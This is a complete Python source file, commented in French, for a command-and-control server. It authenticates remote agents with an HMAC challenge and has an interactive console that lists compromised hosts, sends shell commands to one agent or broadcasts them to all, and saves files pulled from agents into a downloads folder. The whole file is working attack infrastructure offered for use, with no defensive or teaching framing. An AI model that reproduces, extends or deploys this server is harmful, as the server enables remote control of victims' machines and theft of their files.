#!/usr/bin/env python3
# core/server.py - Serveur C2 principal

import socket
import threading
import json
import hashlib
import hmac
import base64
import os
import sys
import time
import logging
from datetime import datetime

# Configuration du logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('logs/c2_server.log'),
        logging.StreamHandler()
    ]
)

class C2Server:
    def __init__(self, host='0.0.0.0', port=4443, key="ChangeThisSecretKey123!"):
        self.host = host
        self.port = port
        self.key = key.encode()
        self.agents = {}
        self.server = None
        self.running = True
        self.command_history = []
        self.temp_results = {}  # Pour stocker les résultats en plusieurs parties
        
    def start(self):
        """Démarrer le serveur C2"""
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((self.host, self.port))
            self.server.listen(10)
            
            logging.info(f"[+] C2 Server démarré sur {self.host}:{self.port}")
            logging.info("[+] En attente de connexions agents...")
            
            # Thread pour accepter les connexions
            accept_thread = threading.Thread(target=self.accept_connections)
            accept_thread.daemon = True
            accept_thread.start()
            
            # Démarrer la console interactive
            self.console()
            
        except Exception as e:
            logging.error(f"Erreur démarrage serveur: {e}")
            sys.exit(1)
            
    def accept_connections(self):
        """Accepter les connexions entrantes"""
        while self.running:
            try:
                client_socket, client_addr = self.server.accept()
                logging.info(f"[+] Nouvelle connexion de {client_addr[0]}:{client_addr[1]}")
                
                # Créer un thread pour chaque agent
                agent_thread = threading.Thread(
                    target=self.handle_agent,
                    args=(client_socket, client_addr)
                )
                agent_thread.daemon = True
                agent_thread.start()
                
            except Exception as e:
                if self.running:
                    logging.error(f"Erreur acceptation connexion: {e}")
                    
    def handle_agent(self, client_socket, client_addr):
        """Gérer un agent connecté"""
        agent_id = None
        
        try:
            # Phase d'authentification
            if not self.authenticate_agent(client_socket):
                logging.warning(f"Échec authentification de {client_addr[0]}")
                client_socket.close()
                return
                
            # Générer ID unique pour l'agent
            agent_id = hashlib.md5(f"{client_addr[0]}:{time.time()}".encode()).hexdigest()[:8]
            
            # Stocker l'agent
            self.agents[agent_id] = {
                'socket': client_socket,
                'address': client_addr[0],
                'port': client_addr[1],
                'connected_at': datetime.now().isoformat(),
                'last_seen': datetime.now().isoformat(),
                'active': True
            }
            
            logging.info(f"[+] Agent authentifié: {agent_id} ({client_addr[0]})")
            
            # Boucle de réception des commandes
            while self.running and agent_id in self.agents:
                try:
                    data = client_socket.recv(4096).decode().strip()
                    if not data:
                        break
                        
                    # Mettre à jour last_seen
                    self.agents[agent_id]['last_seen'] = datetime.now().isoformat()
                    
                    # Traiter les messages
                    if data.startswith("RESULT:"):
                        result = data[7:]
                        self.handle_result(agent_id, result)
                    elif data.startswith("RESULT_PART:"):
                        # Format: RESULT_PART:part_num:total_parts:data_b64
                        parts = data.split(":")
                        if len(parts) == 5:
                            _, part_num, total_parts, result_b64 = parts
                            self.handle_result_part(agent_id, part_num, total_parts, result_b64)
                    elif data == "PING":
                        client_socket.send("PONG\n".encode())
                    elif data.startswith("ERROR:"):
                        error = data[6:]
                        logging.error(f"Agent {agent_id} erreur: {error}")
                    elif data.startswith("FILE:"):
                        # Gestion des fichiers téléchargés
                        self.handle_file_transfer(agent_id, data)
                        
                except Exception as e:
                    logging.error(f"Erreur communication avec {agent_id}: {e}")
                    break
                    
        except Exception as e:
            logging.error(f"Erreur gestion agent {agent_id}: {e}")
            
        finally:
            # Nettoyer la connexion
            if agent_id and agent_id in self.agents:
                del self.agents[agent_id]
                logging.info(f"[-] Agent {agent_id} déconnecté")
            client_socket.close()
            
    def authenticate_agent(self, client_socket):
        """Authentifier un agent"""
        try:
            # Générer challenge
            challenge = os.urandom(16).hex()
            client_socket.send(f"AUTH:{challenge}\n".encode())
            
            # Recevoir réponse (timeout 10 secondes)
            client_socket.settimeout(10)
            response = client_socket.recv(1024).decode().strip()
            client_socket.settimeout(None)
            
            if not response.startswith("AUTH_RESPONSE:"):
                return False
                
            # Vérifier HMAC
            received_hmac = response.split(":")[1]
            expected_hmac = hmac.new(self.key, challenge.encode(), hashlib.sha256).hexdigest()
            
            return hmac.compare_digest(expected_hmac, received_hmac)
            
        except Exception as e:
            logging.error(f"Erreur authentification: {e}")
            return False
            
    def handle_result(self, agent_id, result_b64):
        """Traiter le résultat d'une commande"""
        try:
            result = base64.b64decode(result_b64).decode('utf-8', errors='ignore')
            logging.info(f"[+] Résultat de {agent_id}:\n{result}")
            
            # Sauvegarder dans l'historique
            self.command_history.append({
                'agent_id': agent_id,
                'result': result,
                'timestamp': datetime.now().isoformat()
            })
            
            # Sauvegarder dans un fichier
            try:
                with open(f"logs/results_{agent_id}.txt", "a") as f:
                    f.write(f"{datetime.now().isoformat()}\n{result}\n{'-'*80}\n")
            except:
                pass
                
        except Exception as e:
            logging.error(f"Erreur décodage résultat: {e}")
            
    def handle_result_part(self, agent_id, part_num, total_parts, data_b64):
        """Gérer les résultats en plusieurs parties"""
        try:
            # Initialiser le stockage temporaire si nécessaire
            if agent_id not in self.temp_results:
                self.temp_results[agent_id] = {}
                
            # Décoder la partie
            part_data = base64.b64decode(data_b64).decode('utf-8', errors='ignore')
            self.temp_results[agent_id][part_num] = part_data
            
            # Si toutes les parties sont reçues
            if len(self.temp_results[agent_id]) == int(total_parts):
                # Reconstruire le résultat complet
                full_result = ""
                for i in range(int(total_parts)):
                    if str(i) in self.temp_results[agent_id]:
                        full_result += self.temp_results[agent_id][str(i)]
                    else:
                        full_result += f"[PARTIE {i} MANQUANTE]"
                
                logging.info(f"[+] Résultat de {agent_id}:\n{full_result}")
                
                # Sauvegarder dans l'historique
                self.command_history.append({
                    'agent_id': agent_id,
                    'result': full_result,
                    'timestamp': datetime.now().isoformat()
                })
                
                # Sauvegarder dans un fichier
                try:
                    with open(f"logs/results_{agent_id}.txt", "a") as f:
                        f.write(f"{datetime.now().isoformat()}\n{full_result}\n{'-'*80}\n")
                except:
                    pass
                
                # Nettoyer
                del self.temp_results[agent_id]
                
        except Exception as e:
            logging.error(f"Erreur traitement partie résultat: {e}")
            
    def handle_file_transfer(self, agent_id, data):
        """Gérer le transfert de fichiers"""
        try:
            # Format: FILE:filename:data_b64
            parts = data.split(":", 2)
            if len(parts) == 3:
                _, filename, data_b64 = parts
                file_data = base64.b64decode(data_b64)
                
                # Sauvegarder le fichier
                download_dir = f"downloads/{agent_id}"
                os.makedirs(download_dir, exist_ok=True)
                
                filepath = f"{download_dir}/{filename}"
                with open(filepath, "wb") as f:
                    f.write(file_data)
                    
                logging.info(f"[+] Fichier téléchargé: {filepath}")
                
        except Exception as e:
            logging.error(f"Erreur transfert fichier: {e}")
            
    def send_command(self, agent_id, command):
        """Envoyer une commande à un agent"""
        if agent_id not in self.agents:
            return False, "Agent non trouvé"
            
        try:
            agent = self.agents[agent_id]
            agent['socket'].send(f"CMD:{command}\n".encode())
            return True, "Commande envoyée"
        except Exception as e:
            return False, f"Erreur envoi: {e}"
            
    def list_agents(self):
        """Lister tous les agents actifs"""
        if not self.agents:
            return "Aucun agent connecté"
            
        output = "\n" + "="*80 + "\n"
        output += f"{'ID':<12} {'Adresse':<20} {'Connecté depuis':<28} {'Dernière activité':<28}\n"
        output += "="*80 + "\n"
        
        for agent_id, info in self.agents.items():
            connected = info['connected_at'][:19]  # Prendre seulement date/heure
            last_seen = info['last_seen'][:19]
            output += f"{agent_id:<12} {info['address']:<20} {connected:<28} {last_seen:<28}\n"
            
        output += "="*80
        return output
        
    def console(self):
        """Console interactive"""
        print("\n" + "="*60)
        print("C2 Server - Console Interactive")
        print("="*60)
        print("Commandes disponibles:")
        print("  help                - Afficher cette aide")
        print("  list                - Lister les agents connectés")
        print("  interact <id>       - Interagir avec un agent")
        print("  broadcast <cmd>     - Envoyer commande à tous les agents")
        print("  shell <cmd>         - Alias pour broadcast")
        print("  clear               - Effacer l'écran")
        print("  exit                - Arrêter le serveur")
        print("="*60 + "\n")
        
        while self.running:
            try:
                cmd = input("C2> ").strip()
                
                if not cmd:
                    continue
                    
                if cmd == "exit":
                    self.shutdown()
                    break
                    
                elif cmd == "help":
                    self.show_help()
                    
                elif cmd == "list":
                    print(self.list_agents())
                    
                elif cmd == "clear":
                    os.system('clear')
                    
                elif cmd.startswith("interact "):
                    parts = cmd.split()
                    if len(parts) == 2:
                        self.interact_agent(parts[1])
                    else:
                        print("Usage: interact <agent_id>")
                        
                elif cmd.startswith("broadcast "):
                    command = cmd[10:]
                    self.broadcast_command(command)
                    
                elif cmd.startswith("shell "):
                    command = cmd[6:]
                    self.broadcast_command(command)
                    
                elif cmd.startswith("download "):
                    # Format: download <agent_id> <filepath>
                    parts = cmd.split()
                    if len(parts) == 3:
                        self.request_download(parts[1], parts[2])
                    else:
                        print("Usage: download <agent_id> <filepath>")
                    
                else:
                    print("Commande inconnue. Tapez 'help'")
                    
            except KeyboardInterrupt:
                print("\n[!] Interruption reçue")
                self.shutdown()
                break
                
    def interact_agent(self, agent_id):
        """Mode interaction avec un agent spécifique"""
        if agent_id not in self.agents:
            print(f"Agent {agent_id} non trouvé")
            return
            
        print(f"[+] Interaction avec {agent_id}. Tapez 'exit' pour quitter")
        print("Commandes spéciales: 'screenshot', 'download <file>', 'help'")
        
        while True:
            try:
                cmd = input(f"{agent_id}> ")
                
                if cmd == "exit":
                    break
                elif cmd == "help":
                    print("Commandes disponibles:")
                    print("  help            - Cette aide")
                    print("  exit            - Quitter l'interaction")
                    print("  screenshot      - Prendre une capture d'écran")
                    print("  download <file> - Télécharger un fichier")
                    print("  <commande>      - Exécuter commande shell")
                elif cmd.startswith("download "):
                    filepath = cmd[9:]
                    self.request_download(agent_id, filepath)
                elif cmd:
                    success, msg = self.send_command(agent_id, cmd)
                    if not success:
                        print(f"Erreur: {msg}")
                        
            except KeyboardInterrupt:
                print("\n[+] Retour au menu principal")
                break
                
    def request_download(self, agent_id, filepath):
        """Demander le téléchargement d'un fichier"""
        if agent_id not in self.agents:
            print(f"Agent {agent_id} non trouvé")
            return
            
        print(f"[+] Demande de téléchargement de {filepath} depuis {agent_id}")
        success, msg = self.send_command(agent_id, f"download {filepath}")
        if not success:
            print(f"Erreur: {msg}")
                
    def broadcast_command(self, command):
        """Envoyer commande à tous les agents"""
        if not self.agents:
            print("Aucun agent connecté")
            return
            
        print(f"[+] Envoi de la commande '{command}' à {len(self.agents)} agents")
        
        for agent_id in list(self.agents.keys()):
            success, msg = self.send_command(agent_id, command)
            if success:
                print(f"  ✓ Envoyé à {agent_id}")
            else:
                print(f"  ✗ Échec {agent_id}: {msg}")
                
    def show_help(self):
        """Afficher l'aide"""
        help_text = """
╔══════════════════════════════════════════════════════════════════════════════╗
║                         COMMANDES DISPONIBLES                                 ║
╠══════════════════════════════════════════════════════════════════════════════╣
║ help                Afficher cette aide                                       ║
║ list                Lister tous les agents connectés                          ║
║ interact <id>       Interagir avec un agent spécifique                        ║
║ broadcast <cmd>     Envoyer une commande à tous les agents                    ║
║ shell <cmd>         Alias pour broadcast                                      ║
║ download <id> <file> Télécharger un fichier depuis un agent                   ║
║ clear               Effacer l'écran                                           ║
║ exit                Arrêter le serveur C2                                     ║
╚══════════════════════════════════════════════════════════════════════════════╝
        """
        print(help_text)
        
    def shutdown(self):
        """Arrêter proprement le serveur"""
        logging.info("[!] Arrêt du serveur C2...")
        self.running = False
        
        # Fermer toutes les connexions agents
        for agent_id, agent in self.agents.items():
            try:
                agent['socket'].close()
            except:
                pass
                
        # Fermer le socket serveur
        if self.server:
            self.server.close()
            
        logging.info("[✓] Serveur arrêté")

if __name__ == "__main__":
    # Configuration
    HOST = '0.0.0.0'  # Écouter sur toutes les interfaces
    PORT = 4443
    KEY = "MySuperSecretKeyForC2Server123!"  # À changer !
    
    # Démarrer le serveur
    server = C2Server(HOST, PORT, KEY)
    server.start()
